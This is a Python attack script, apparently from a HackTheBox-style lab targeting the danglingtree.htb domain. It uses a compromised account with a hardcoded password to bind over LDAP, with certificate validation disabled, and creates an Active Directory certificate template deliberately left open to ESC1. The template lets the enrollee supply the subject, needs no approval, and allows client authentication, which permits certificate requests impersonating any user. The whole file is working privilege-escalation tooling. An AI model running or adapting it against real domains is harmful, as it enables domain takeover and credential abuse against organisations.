#!/usr/bin/env python3
# Create the ghost EmployeeAuthTemplate as an ESC1-vulnerable pKICertificateTemplate.
# Jake.h is in Template_Editors -> has CreateChild on the Certificate Templates container.
from ldap3 import Server, Connection, ALL, NTLM, Tls
import ssl, uuid, sys

HOST = '10.129.6.211'
USER = 'danglingtree.htb\\jake.h'
PASS = 'NewPass@123'

tls = Tls(validate=ssl.CERT_NONE)
server = Server(HOST, port=636, use_ssl=True, tls=tls, get_info=ALL)
conn = Connection(server, user=USER, password=PASS, authentication=NTLM)
if not conn.bind():
    print(f"[-] Bind failed: {conn.result}"); sys.exit(1)
print(f"[*] Bind: {conn.result['description']}")

base = "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb"
template_dn = f"CN=EmployeeAuthTemplate,{base}"

r1 = str(uuid.uuid4().int)[:8]
r2 = str(uuid.uuid4().int)[:8]
oid_value = f"1.3.6.1.4.1.311.21.8.{r1}.{r2}"
print(f"[*] OID: {oid_value}")

conn.delete(template_dn)
print(f"[*] Delete old (ignore if none): {conn.result['description']}")

attrs = {
    'objectClass': ['top', 'pKICertificateTemplate'],
    'cn': 'EmployeeAuthTemplate',
    'displayName': 'EmployeeAuthTemplate',
    'msPKI-Cert-Template-OID': oid_value,
    'msPKI-Certificate-Name-Flag': '1',          # ENROLLEE_SUPPLIES_SUBJECT (ESC1)
    'msPKI-Enrollment-Flag': '0',                 # no manager approval
    'msPKI-RA-Signature': '0',                    # no authorized signatures
    'msPKI-Minimal-Key-Size': '2048',
    'msPKI-Template-Schema-Version': '2',
    'msPKI-Template-Minor-Revision': '1',
    'pKIExtendedKeyUsage': ['1.3.6.1.5.5.7.3.2'], # Client Authentication EKU -> PKINIT
    'msPKI-Certificate-Application-Policy': ['1.3.6.1.5.5.7.3.2'],
    'pKIDefaultKeySpec': '2',
    'pKIMaxIssuingDepth': '-1',
    'pKIKeyUsage': b'\x86\x00',
    'pKIExpirationPeriod': b'\x00\x40\x39\x87\x2e\xe1\xfe\xff',
    'pKIOverlapPeriod': b'\x00\x80\xa6\x0a\xff\xde\xff\xff',
    'revision': '100',
    'flags': '66104',
    'pKIDefaultCSPs': [
        '2,Microsoft Base Cryptographic Provider v1.0',
        '1,Microsoft Enhanced Cryptographic Provider v1.0'
    ],
}
conn.add(template_dn, attributes=attrs)
print(f"[*] Create template: {conn.result['description']} -> {conn.result.get('message','')[:120]}")

guid = str(uuid.uuid4()).upper()
oid_dn = f"CN={guid},CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=danglingtree,DC=htb"
oid_attrs = {
    'objectClass': ['top', 'msPKI-Enterprise-Oid'],
    'cn': guid,
    'displayName': 'EmployeeAuthTemplate',
    'msPKI-Cert-Template-OID': oid_value,
    'flags': '2',
}
conn.add(oid_dn, attributes=oid_attrs)
print(f"[*] Create OID object: {conn.result['description']}")
conn.unbind()
print("[+] Done")
